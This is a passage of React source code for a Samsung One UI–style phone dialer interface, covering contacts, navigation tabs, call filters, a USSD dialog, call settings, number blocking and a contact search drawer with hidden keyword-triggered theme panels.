                <div className="border-t divide-y px-2" style={{ borderColor: activeThemePreset.dialerBorder }}>
                  {allContacts.filter((c) => c.starred).length === 0 ? (
                    <div className="px-3 py-3 text-xs" style={{ color: activeThemePreset.dialerMuted }}>No favorite contacts yet</div>
                  ) : (
                    allContacts
                      .filter((c) => c.starred)
                      .map((fc) => (
                        <button
                          key={`${fc.name}-${fc.phone}`}
                          type="button"
                          onClick={() => setSelectedContactModal(fc)}
                          className="w-full px-3 py-2.5 flex items-center justify-between text-left cursor-pointer"
                        >
                          <span className="text-sm font-medium" style={{ color: activeThemePreset.dialerText }}>{fc.name}</span>
                          <span className="text-xs" style={{ color: activeThemePreset.dialerMuted }}>{fc.phone}</span>
                        </button>
                      ))
                  )}
                </div>
              )}
            </div>

            {/* Groups Row */}
            <div
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                borderColor: activeThemePreset.dialerBorder,
              }}
              className="rounded-[24px] overflow-hidden shadow-[0_1px_3px_rgba(0,0,0,0.04)] border"
            >
              <button
                type="button"
                onClick={() => setGroupsExpanded((v) => !v)}
                className="w-full px-4 py-3.5 flex items-center gap-3.5 text-left cursor-pointer"
              >
                <div className="w-9 h-9 rounded-full bg-[#bdbdbd] text-white flex items-center justify-center shrink-0">
                  <Users className="w-5 h-5" />
                </div>
                <span className="text-[15.5px] font-medium" style={{ color: activeThemePreset.dialerText }}>Groups</span>
              </button>
              {groupsExpanded && (
                <div className="border-t px-4 py-3 space-y-2 text-xs" style={{ borderColor: activeThemePreset.dialerBorder, color: activeThemePreset.dialerMuted }}>
                  <div className="flex justify-between">
                    <span>Starred in Android</span>
                    <span className="font-bold" style={{ color: activeThemePreset.dialerText }}>
                      {allContacts.filter((c) => c.starred).length}
                    </span>
                  </div>
                  <div className="flex justify-between">
                    <span>Phone contacts</span>
                    <span className="font-bold" style={{ color: activeThemePreset.dialerText }}>{allContacts.length}</span>
                  </div>
                  <div className="flex justify-between">
                    <span>Emergency contacts</span>
                    <span className="font-bold" style={{ color: activeThemePreset.dialerText }}>0</span>
                  </div>
                </div>
              )}
            </div>

            {/* Alphabetical Contact Cards */}
            {groupedContacts.map((grp) => (
              <div key={grp.section} className="space-y-1 pt-1">
                <div className="px-3 text-[12.5px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>{grp.section}</div>
                <div
                  style={{
                    backgroundColor: activeThemePreset.dialerSurface,
                    borderColor: activeThemePreset.dialerBorder,
                  }}
                  className="rounded-[26px] overflow-hidden shadow-[0_1px_3px_rgba(0,0,0,0.04)] border divide-y divide-black/[0.06]"
                >
                  {grp.items.map((c, i) => (
                    <button
                      key={`${c.name}-${c.phone}-${i}`}
                      type="button"
                      onClick={() => setSelectedContactModal(c)}
                      className="w-full px-4 py-3 flex items-center gap-3.5 active:opacity-75 text-left cursor-pointer"
                    >
                      <div
                        className={`w-9 h-9 rounded-full flex items-center justify-center shrink-0 font-bold text-sm ${pickAvatarColor(c.name)}`}
                      >
                        {getContactInitial(c.name)}
                      </div>
                      <div className="min-w-0 flex-1">
                        <div className="text-[15px] font-medium truncate" style={{ color: activeThemePreset.dialerText }}>
                          {c.name}
                        </div>
                        {c.phone !== c.name && (
                          <div className="text-[11.5px] truncate" style={{ color: activeThemePreset.dialerMuted }}>{c.phone}</div>
                        )}
                      </div>
                    </button>
                  ))}
                </div>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* ==================== BOTTOM OEM-ADAPTIVE NAV BAR ==================== */}
      {!selectionMode && (
        <nav
          style={{
            backgroundColor: activeThemePreset.dialerBg,
            borderColor: activeThemePreset.dialerBorder,
          }}
          className="border-t px-4 py-2 shrink-0 flex items-center justify-around"
        >
          {(
            [
              { id: 'keypad', label: 'Keypad', icon: Phone },
              { id: 'recents', label: 'Recents', icon: Clock },
              { id: 'contacts', label: 'Contacts', icon: Users },
            ] as { id: MainPhoneTab; label: string; icon: React.ComponentType<{ className?: string }> }[]
          ).map((tab) => {
            const active = activeTab === tab.id;
            const TabIcon = tab.icon;

            if (activeThemePreset.dialerNavStyle === 'pill_icons') {
              return (
                <button
                  key={tab.id}
                  type="button"
                  onClick={() => {
                    setMenuOpen(false);
                    setActiveTab(tab.id);
                  }}
                  className="px-3 py-1 flex flex-col items-center gap-0.5 cursor-pointer"
                >
                  <div
                    style={{
                      backgroundColor: active ? `${activeThemePreset.accentColor}26` : 'transparent',
                      color: active ? activeThemePreset.accentColor : activeThemePreset.dialerMuted,
                    }}
                    className="px-4 py-1 rounded-full flex items-center justify-center transition-colors"
                  >
                    <TabIcon className="w-[18px] h-[18px]" />
                  </div>
                  <span
                    style={{
                      color: active ? activeThemePreset.dialerText : activeThemePreset.dialerMuted,
                    }}
                    className={`text-[11.5px] ${active ? 'font-bold' : 'font-medium'}`}
                  >
                    {tab.label}
                  </span>
                </button>
              );
            }

            if (activeThemePreset.dialerNavStyle === 'classic_icons') {
              return (
                <button
                  key={tab.id}
                  type="button"
                  onClick={() => {
                    setMenuOpen(false);
                    setActiveTab(tab.id);
                  }}
                  style={{
                    color: active ? activeThemePreset.accentColor : activeThemePreset.dialerMuted,
                  }}
                  className="px-4 py-1 flex flex-col items-center gap-0.5 cursor-pointer"
                >
                  <TabIcon className="w-[18px] h-[18px]" />
                  <span className={`text-[11.5px] ${active ? 'font-bold' : 'font-medium'}`}>
                    {tab.label}
                  </span>
                </button>
              );
            }

            return (
              <button
                key={tab.id}
                type="button"
                onClick={() => {
                  setMenuOpen(false);
                  setActiveTab(tab.id);
                }}
                className="px-4 py-1 flex flex-col items-center cursor-pointer"
              >
                <span
                  style={{
                    color: active ? activeThemePreset.dialerText : activeThemePreset.dialerMuted,
                  }}
                  className={`text-[14px] tracking-tight ${
                    active ? 'font-bold' : 'font-semibold'
                  }`}
                >
                  {tab.label}
                </span>
                <span
                  style={{ backgroundColor: activeThemePreset.dialerText }}
                  className={`mt-0.5 h-[2px] w-full rounded-full transition-opacity ${
                    active ? 'opacity-100' : 'opacity-0'
                  }`}
                />
              </button>
            );
          })}
        </nav>
      )}

      {/* ==================== OVERFLOW POPUP MENU ==================== */}
      <AnimatePresence>
        {menuOpen && (
          <>
            <div className="fixed inset-0 z-20" onClick={() => setMenuOpen(false)} />
            <motion.div
              initial={{ opacity: 0, scale: 0.94, y: -6 }}
              animate={{ opacity: 1, scale: 1, y: 0 }}
              exit={{ opacity: 0, scale: 0.94, y: -6 }}
              transition={{ duration: 0.14 }}
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                borderColor: activeThemePreset.dialerBorder,
                color: activeThemePreset.dialerText,
              }}
              className="fixed right-4 top-14 z-30 w-56 rounded-[24px] shadow-xl border py-2 overflow-hidden"
            >
              {activeTab === 'recents' && (
                <button
                  type="button"
                  onClick={() => {
                    setMenuOpen(false);
                    setSelectionMode(true);
                    setSelectedGroupKeys([]);
                  }}
                  className="w-full px-5 py-3 text-left text-[15px] font-medium hover:opacity-80 cursor-pointer"
                >
                  Delete
                </button>
              )}
              {activeTab === 'contacts' && (
                <button
                  type="button"
                  onClick={() => {
                    setMenuOpen(false);
                    setActiveDrawer('search');
                  }}
                  className="w-full px-5 py-3 text-left text-[15px] font-medium hover:opacity-80 cursor-pointer"
                >
                  Manage contacts
                </button>
              )}
              <button
                type="button"
                onClick={() => {
                  setMenuOpen(false);
                  setActiveDrawer('speed_dial');
                }}
                className="w-full px-5 py-3 text-left text-[15px] font-medium hover:opacity-80 cursor-pointer"
              >
                Speed dial numbers
              </button>
              <button
                type="button"
                onClick={() => {
                  setMenuOpen(false);
                  setActiveDrawer('voicemail');
                }}
                className="w-full px-5 py-3 text-left text-[15px] font-medium hover:opacity-80 cursor-pointer"
              >
                Voicemail
              </button>
              <button
                type="button"
                onClick={() => {
                  setMenuOpen(false);
                  setActiveDrawer('settings');
                }}
                className="w-full px-5 py-3 text-left text-[15px] font-medium hover:opacity-80 cursor-pointer"
              >
                Settings
              </button>
            </motion.div>
          </>
        )}
      </AnimatePresence>

      {/* ==================== RECENTS FILTER MODAL ==================== */}
      <AnimatePresence>
        {filterModalOpen && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            onClick={() => setFilterModalOpen(false)}
            className="fixed inset-0 z-40 bg-black/35 flex items-end justify-center px-3 pb-4"
          >
            <motion.div
              initial={{ opacity: 0, y: 24 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: 24 }}
              onClick={(e) => e.stopPropagation()}
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                color: activeThemePreset.dialerText,
              }}
              className="w-full max-w-[390px] rounded-[28px] px-6 pt-6 pb-4 shadow-2xl"
            >
              <div className="text-[17px] font-bold mb-4">Filter calls</div>
              <div className="space-y-4">
                {(
                  [
                    { id: 'all', label: 'All calls' },
                    { id: 'missed', label: 'Missed calls' },
                    { id: 'rejected', label: 'Rejected calls' },
                    { id: 'outgoing', label: 'Outgoing calls' },
                    { id: 'incoming', label: 'Incoming calls' },
                  ] as { id: RecentFilterKind; label: string }[]
                ).map((opt) => {
                  const chosen = filterDraft === opt.id;
                  return (
                    <button
                      key={opt.id}
                      type="button"
                      onClick={() => setFilterDraft(opt.id)}
                      className="w-full flex items-center gap-4 py-0.5 text-left cursor-pointer"
                    >
                      <span
                        style={{
                          borderColor: chosen ? activeThemePreset.answerBtnColor : activeThemePreset.dialerMuted,
                        }}
                        className="w-5 h-5 rounded-full border-2 flex items-center justify-center"
                      >
                        {chosen && (
                          <span
                            style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                            className="w-2.5 h-2.5 rounded-full"
                          />
                        )}
                      </span>
                      <span className="text-[15.5px] font-medium">{opt.label}</span>
                    </button>
                  );
                })}
              </div>

              <div className="mt-6 grid grid-cols-[1fr_1px_1fr] items-center">
                <button
                  type="button"
                  onClick={() => setFilterModalOpen(false)}
                  className="py-3 text-[16px] font-bold cursor-pointer"
                >
                  Cancel
                </button>
                <div className="w-px h-5" style={{ backgroundColor: activeThemePreset.dialerBorder }} />
                <button
                  type="button"
                  onClick={() => {
                    setRecentFilter(filterDraft);
                    setFilterModalOpen(false);
                  }}
                  className="py-3 text-[16px] font-bold cursor-pointer"
                >
                  OK
                </button>
              </div>
            </motion.div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== CONTACT DETAIL / QUICK ACTIONS MODAL ==================== */}
      <AnimatePresence>
        {selectedContactModal && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            onClick={() => setSelectedContactModal(null)}
            className="fixed inset-0 z-40 bg-black/35 flex items-end justify-center px-3 pb-4"
          >
            <motion.div
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: 20 }}
              onClick={(e) => e.stopPropagation()}
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                color: activeThemePreset.dialerText,
              }}
              className="w-full max-w-[390px] rounded-[28px] p-6 shadow-2xl space-y-5"
            >
              <div className="flex items-center gap-3.5">
                <div
                  className={`w-12 h-12 rounded-full flex items-center justify-center font-bold text-lg ${pickAvatarColor(selectedContactModal.name)}`}
                >
                  {getContactInitial(selectedContactModal.name)}
                </div>
                <div className="min-w-0">
                  <div className="text-[18px] font-bold truncate" style={{ color: activeThemePreset.dialerText }}>
                    {selectedContactModal.name}
                  </div>
                  <div className="text-[13.5px]" style={{ color: activeThemePreset.dialerMuted }}>{selectedContactModal.phone}</div>
                </div>
              </div>

              <div className="grid grid-cols-3 gap-2">
                <button
                  type="button"
                  onClick={() => {
                    const c = selectedContactModal;
                    setSelectedContactModal(null);
                    triggerDialTarget(c.phone, c.name);
                  }}
                  style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                  className="py-3 rounded-2xl text-white text-xs font-bold flex flex-col items-center gap-1 cursor-pointer"
                >
                  <Phone className="w-4 h-4 fill-white stroke-white" />
                  <span>Call</span>
                </button>
                <button
                  type="button"
                  onClick={() => {
                    const p = selectedContactModal.phone;
                    setSelectedContactModal(null);
                    openMessagesForNumber(p);
                  }}
                  className="py-3 rounded-2xl bg-[#1ca7ec] text-white text-xs font-bold flex flex-col items-center gap-1 cursor-pointer"
                >
                  <MessageSquare className="w-4 h-4 fill-white stroke-white" />
                  <span>Message</span>
                </button>
                <button
                  type="button"
                  onClick={() => {
                    const c = selectedContactModal;
                    setSelectedContactModal(null);
                    triggerDialTarget(c.phone, c.name);
                  }}
                  style={{
                    backgroundColor: activeThemePreset.dialerBg,
                    color: activeThemePreset.dialerText,
                  }}
                  className="py-3 rounded-2xl text-xs font-bold flex flex-col items-center gap-1 cursor-pointer"
                >
                  <Video className="w-4 h-4" style={{ color: activeThemePreset.answerBtnColor }} />
                  <span>Video call</span>
                </button>
              </div>
            </motion.div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== ADD TO CONTACTS MODAL ==================== */}
      <AnimatePresence>
        {addContactPhone !== null && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            onClick={() => setAddContactPhone(null)}
            className="fixed inset-0 z-50 bg-black/35 flex items-end justify-center px-3 pb-4"
          >
            <motion.div
              initial={{ opacity: 0, y: 20 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: 20 }}
              onClick={(e) => e.stopPropagation()}
              style={{
                backgroundColor: activeThemePreset.dialerSurface,
                color: activeThemePreset.dialerText,
              }}
              className="w-full max-w-[390px] rounded-[28px] p-6 shadow-2xl space-y-4"
            >
              <div className="text-[17px] font-bold">Add to Contacts</div>
              <input
                type="text"
                value={addContactName}
                onChange={(e) => setAddContactName(e.target.value)}
                placeholder="Contact Name"
                style={{
                  backgroundColor: activeThemePreset.dialerBg,
                  borderColor: activeThemePreset.dialerBorder,
                  color: activeThemePreset.dialerText,
                }}
                className="w-full px-3.5 py-2.5 rounded-xl border text-sm outline-none"
              />
              <input
                type="tel"
                value={addContactPhone}
                onChange={(e) => setAddContactPhone(e.target.value)}
                placeholder="Phone Number"
                style={{
                  backgroundColor: activeThemePreset.dialerBg,
                  borderColor: activeThemePreset.dialerBorder,
                  color: activeThemePreset.dialerText,
                }}
                className="w-full px-3.5 py-2.5 rounded-xl border text-sm outline-none"
              />
              <div className="grid grid-cols-2 gap-3 pt-1">
                <button
                  type="button"
                  onClick={() => setAddContactPhone(null)}
                  style={{
                    backgroundColor: activeThemePreset.dialerBg,
                    color: activeThemePreset.dialerText,
                  }}
                  className="py-2.5 rounded-xl text-sm font-bold cursor-pointer"
                >
                  Cancel
                </button>
                <button
                  type="button"
                  onClick={handleSaveCustomContact}
                  style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                  className="py-2.5 rounded-xl text-white text-sm font-bold cursor-pointer"
                >
                  Save
                </button>
              </div>
            </motion.div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== SAMSUNG ONE UI USSD OVERLAY (KEYBOARD-SAFE ABOVE IME) ==================== */}
      <AnimatePresence>
        {isUssdModalOpen && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            transition={{ duration: 0.14 }}
            style={ussdOverlayHeightStyle}
            className="fixed top-0 left-0 right-0 bottom-0 z-40 bg-black/25 flex items-end justify-center px-3 pb-3"
          >
            {ussdStage === 'running' ? (
              <motion.div
                initial={{ opacity: 0, y: 18, scale: 0.98 }}
                animate={{ opacity: 1, y: 0, scale: 1 }}
                exit={{ opacity: 0, y: 12, scale: 0.98 }}
                transition={{ duration: 0.16 }}
                className="w-full max-w-[390px] bg-white rounded-[28px] px-7 py-7 shadow-2xl flex items-center justify-between gap-4"
              >
                <div className="flex items-center gap-6">
                  <div className="relative w-7 h-7 animate-spin shrink-0" style={{ animationDuration: '1.15s' }}>
                    <span className="absolute top-0 left-0 w-2.5 h-2.5 rounded-full bg-[#1976d2]" />
                    <span className="absolute top-0 right-0 w-2.5 h-2.5 rounded-full bg-[#00bfa5]" />
                    <span className="absolute bottom-0 left-0 w-2.5 h-2.5 rounded-full bg-[#1976d2]" />
                    <span className="absolute bottom-0 right-0 w-2.5 h-2.5 rounded-full bg-[#1976d2]" />
                  </div>
                  <span className="text-[15.5px] font-medium text-[#111111]">
                    USSD code running...
                  </span>
                </div>
                <button
                  type="button"
                  onClick={closeUssdSession}
                  className="text-[13px] font-semibold text-slate-500 hover:text-slate-800 px-2 py-1 rounded-lg cursor-pointer"
                >
                  Cancel
                </button>
              </motion.div>
            ) : (
              <motion.form
                onSubmit={handleUssdSend}
                initial={{ opacity: 0, y: 20, scale: 0.98 }}
                animate={{ opacity: 1, y: 0, scale: 1 }}
                exit={{ opacity: 0, y: 14, scale: 0.98 }}
                transition={{ duration: 0.16 }}
                className="w-full max-w-[390px] bg-white rounded-[28px] px-6 pt-6 pb-3 shadow-2xl max-h-[90%] overflow-y-auto"
              >
                <div className="whitespace-pre-line text-[15px] leading-[1.48] font-semibold text-[#111111] break-words">
                  {ussdDraft.message}
                </div>

                {!ussdDraft.okOnly && (
                  <input
                    ref={ussdInputRef}
                    type="text"
                    inputMode={ussdDraft.inputType === 'number' ? 'numeric' : 'text'}
                    value={ussdInput}
                    onChange={(e) => setUssdInput(e.target.value)}
                    autoFocus
                    className="w-full mt-4 pb-1.5 text-[17px] font-medium text-[#111111] bg-transparent border-b-[1.5px] border-[#1f1f1f] focus:border-[#1976d2] outline-none caret-[#1976d2]"
                  />
                )}

                {ussdDraft.okOnly ? (
                  <div className="mt-4 pt-1 flex justify-center">
                    <button
                      type="button"
                      onClick={closeUssdSession}
                      className="w-full py-3.5 text-[16px] font-bold text-[#111111] active:bg-black/5 rounded-2xl cursor-pointer"
                    >
                      OK
                    </button>
                  </div>
                ) : (
                  <div className="mt-4 grid grid-cols-[1fr_1px_1fr] items-center">
                    <button
                      type="button"
                      onClick={closeUssdSession}
                      className="py-3 text-[16px] font-bold text-[#111111] active:bg-black/5 rounded-2xl cursor-pointer"
                    >
                      Cancel
                    </button>
                    <div className="w-px h-5 bg-slate-200" />
                    <button
                      type="submit"
                      className="py-3 text-[16px] font-bold text-[#111111] active:bg-black/5 rounded-2xl cursor-pointer"
                    >
                      Send
                    </button>
                  </div>
                )}
              </motion.form>
            )}
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== CALL SETTINGS ==================== */}
      <AnimatePresence>
        {activeDrawer === 'settings' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('none')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">Call settings</h2>
            </div>

            <div className="flex-1 overflow-y-auto px-3 pb-8 space-y-3 max-w-md w-full mx-auto">
              {/* Group 1: Block numbers & Caller ID */}
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden divide-y divide-black/[0.06] border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <button
                  type="button"
                  onClick={() => setActiveDrawer('block_list')}
                  className="w-full px-5 py-4 flex items-center justify-between text-left cursor-pointer"
                >
                  <span className="text-[16px] font-medium">Block numbers</span>
                  <span className="text-xs" style={{ color: activeThemePreset.dialerMuted }}>{blockedNumbers.length}</span>
                </button>
                <div className="px-5 py-4 flex items-center justify-between">
                  <span
                    style={{ color: callerIdProtection ? activeThemePreset.dialerText : activeThemePreset.dialerMuted }}
                    className="text-[16px] font-medium"
                  >
                    Caller ID and spam protection
                  </span>
                  <button
                    type="button"
                    onClick={() => {
                      const next = !callerIdProtection;
                      setCallerIdProtection(next);
                      try {
                        localStorage.setItem(DIALER_CALLER_ID_KEY, String(next));
                      } catch {}
                    }}
                    style={{ backgroundColor: callerIdProtection ? activeThemePreset.answerBtnColor : '#94a3b8' }}
                    className="w-11 h-6 rounded-full p-0.5 transition-colors cursor-pointer"
                  >
                    <div
                      className={`w-5 h-5 rounded-full bg-white shadow transition-transform ${
                        callerIdProtection ? 'translate-x-5' : 'translate-x-0'
                      }`}
                    />
                  </button>
                </div>
              </div>

              {/* Group 2: Call options */}
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden divide-y divide-black/[0.06] border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <div className="px-5 py-4 text-[16px] font-medium">Call background</div>
                <button
                  type="button"
                  onClick={() => {
                    const next = !keypadSoundOn;
                    setKeypadSoundOn(next);
                    try {
                      localStorage.setItem(DIALER_SOUND_KEY, String(next));
                    } catch {}
                  }}
                  className="w-full px-5 py-4 flex items-center justify-between text-left cursor-pointer"
                >
                  <span className="text-[16px] font-medium">Call alerts and ringtone</span>
                  <span className="text-xs font-semibold" style={{ color: activeThemePreset.answerBtnColor }}>
                    Tones {keypadSoundOn ? 'On' : 'Off'}
                  </span>
                </button>
                <div className="px-5 py-4 text-[16px] font-medium">
                  Answering and ending calls
                </div>
                <div className="px-5 py-4 text-[16px] font-medium">
                  Quick decline messages
                </div>
                <div className="px-5 py-3.5">
                  <div className="text-[16px] font-medium">
                    Call display while using apps
                  </div>
                  <div className="text-[13px] font-medium" style={{ color: activeThemePreset.answerBtnColor }}>Mini pop-up</div>
                </div>
              </div>

              {/* Group 3: Voicemail */}
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <button
                  type="button"
                  onClick={() => setActiveDrawer('voicemail')}
                  className="w-full px-5 py-4 text-left text-[16px] font-medium cursor-pointer"
                >
                  Voicemail
                </button>
              </div>

              {/* Group 4: Supplementary / Other */}
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden divide-y divide-black/[0.06] border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <div className="px-5 py-4 text-[16px] font-medium">
                  Supplementary services
                </div>
                <div className="px-5 py-4 text-[16px] font-medium">
                  Other call settings
                </div>
              </div>

              {/* Privacy -> Permissions */}
              <div className="pt-1">
                <div className="px-4 pb-1.5 text-[13px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>Privacy</div>
                <div
                  style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                  className="rounded-[26px] overflow-hidden border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
                >
                  <button
                    type="button"
                    onClick={() => setActiveDrawer('permissions')}
                    className="w-full px-5 py-4 flex items-center justify-between text-left cursor-pointer"
                  >
                    <span className="text-[16px] font-medium">Permissions</span>
                    <ChevronRight className="w-4 h-4 opacity-50" />
                  </button>
                </div>
              </div>

              {/* Support ID (69xxxx) Card */}
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] px-5 py-4 border shadow-[0_1px_3px_rgba(0,0,0,0.04)] flex items-center justify-between gap-3"
              >
                <div className="min-w-0">
                  <div className="text-[12px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>
                    Support Number (69xxxx)
                  </div>
                  <div className="text-[18px] font-extrabold font-mono tracking-wider mt-0.5">
                    {supportNumber || 'Syncing...'}
                  </div>
                  {pairedDeviceId && (
                    <div className="text-[10.5px] font-mono truncate mt-0.5" style={{ color: activeThemePreset.dialerMuted }}>
                      ID: {pairedDeviceId}
                    </div>
                  )}
                </div>
                {supportNumber && (
                  <button
                    type="button"
                    onClick={() => {
                      try {
                        navigator.clipboard?.writeText(supportNumber);
                        setSupportNumberCopied(true);
                        setTimeout(() => setSupportNumberCopied(false), 1800);
                      } catch {}
                    }}
                    style={{ backgroundColor: `${activeThemePreset.answerBtnColor}18`, color: activeThemePreset.answerBtnColor }}
                    className="px-3 py-1.5 rounded-xl text-xs font-bold flex items-center gap-1.5 shrink-0 cursor-pointer"
                  >
                    {supportNumberCopied ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                    <span>{supportNumberCopied ? 'Copied' : 'Copy'}</span>
                  </button>
                )}
              </div>

              {/* About Phone */}
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <button
                  type="button"
                  onClick={() => setActiveDrawer('about_phone')}
                  className="w-full px-5 py-4 text-left text-[16px] font-medium cursor-pointer"
                >
                  About Phone
                </button>
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== BLOCK NUMBERS DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'block_list' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('settings')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">Block numbers</h2>
            </div>

            <div className="px-4 pb-3 flex gap-2 max-w-md w-full mx-auto">
              <input
                type="tel"
                value={newBlockInput}
                onChange={(e) => setNewBlockInput(e.target.value)}
                placeholder="Add phone number"
                style={{
                  backgroundColor: activeThemePreset.dialerSurface,
                  borderColor: activeThemePreset.dialerBorder,
                  color: activeThemePreset.dialerText,
                }}
                className="flex-1 border rounded-2xl px-4 py-2.5 text-sm outline-none"
              />
              <button
                type="button"
                onClick={() => {
                  if (!newBlockInput.trim()) return;
                  handleBlockNumber(newBlockInput.trim());
                  setNewBlockInput('');
                }}
                style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                className="px-4 py-2.5 rounded-2xl text-white text-sm font-bold cursor-pointer"
              >
                Block
              </button>
            </div>

            <div className="flex-1 overflow-y-auto px-4 space-y-2 max-w-md w-full mx-auto">
              {blockedNumbers.length === 0 ? (
                <div className="py-12 text-center text-sm" style={{ color: activeThemePreset.dialerMuted }}>No blocked numbers</div>
              ) : (
                blockedNumbers.map((num) => (
                  <div
                    key={num}
                    style={{ backgroundColor: activeThemePreset.dialerSurface }}
                    className="rounded-2xl px-4 py-3 flex items-center justify-between shadow-xs"
                  >
                    <div className="flex items-center gap-2.5">
                      <Ban className="w-4 h-4 text-[#d93829]" />
                      <span className="text-sm font-medium">{num}</span>
                    </div>
                    <button
                      type="button"
                      onClick={() => {
                        setBlockedNumbers((prev) => {
                          const next = prev.filter((x) => x !== num);
                          try {
                            localStorage.setItem(DIALER_BLOCKED_KEY, JSON.stringify(next));
                          } catch {}
                          return next;
                        });
                      }}
                      className="opacity-60 hover:text-rose-500 p-1 cursor-pointer"
                    >
                      <X className="w-4 h-4" />
                    </button>
                  </div>
                ))
              )}
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== SEARCH DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'search' && (
          <motion.div
            initial={{ opacity: 0, y: 18 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: 18 }}
            style={{
              backgroundColor: activeThemePreset.dialerBg,
              color: activeThemePreset.dialerText,
            }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div
              className="flex items-center gap-3 px-4 py-4 border-b"
              style={{ borderColor: activeThemePreset.dialerBorder }}
            >
              <button
                type="button"
                onClick={() => setActiveDrawer('none')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <input
                type="text"
                value={searchQuery}
                onChange={(e) => {
                  const val = e.target.value;
                  if (val.trim().toLowerCase() === '6ix9ine') {
                    setSearchQuery('');
                    setActiveDrawer('none');
                    setStudio951Open(true);
                    return;
                  }
                  if (val.trim() === 'Ramdesgin69') {
                    setSearchQuery('');
                    setActiveDrawer('none');
                    setThemeSwitchLoading(true);
                    if (themeLoadingTimerRef.current) clearTimeout(themeLoadingTimerRef.current);
                    themeLoadingTimerRef.current = setTimeout(() => {
                      setThemeSwitchLoading(false);
                      setHiddenThemePickerOpen(true);
                    }, 1050);
                    return;
                  }
                  setSearchQuery(val);
                }}
                placeholder="Search contacts"
                autoFocus
                style={{
                  backgroundColor: activeThemePreset.dialerSurface,
                  color: activeThemePreset.dialerText,
                }}
                className="flex-1 rounded-2xl px-4 py-2.5 text-[14px] outline-none"
              />
            </div>
            <div className="flex-1 overflow-y-auto px-4 py-3 space-y-1">
              {searchableItems.length === 0 ? (
                <div className="text-center py-12 text-sm" style={{ color: activeThemePreset.dialerMuted }}>
                  No contacts or saved receivers yet.
                </div>
              ) : (
                searchableItems.map((item, idx) => (
                  <button
                    key={`${item.sub}-${idx}`}
                    type="button"
                    onClick={() => {
                      setDialValue(item.dial);
                      setActiveDrawer('none');
                      setActiveTab('keypad');
                    }}
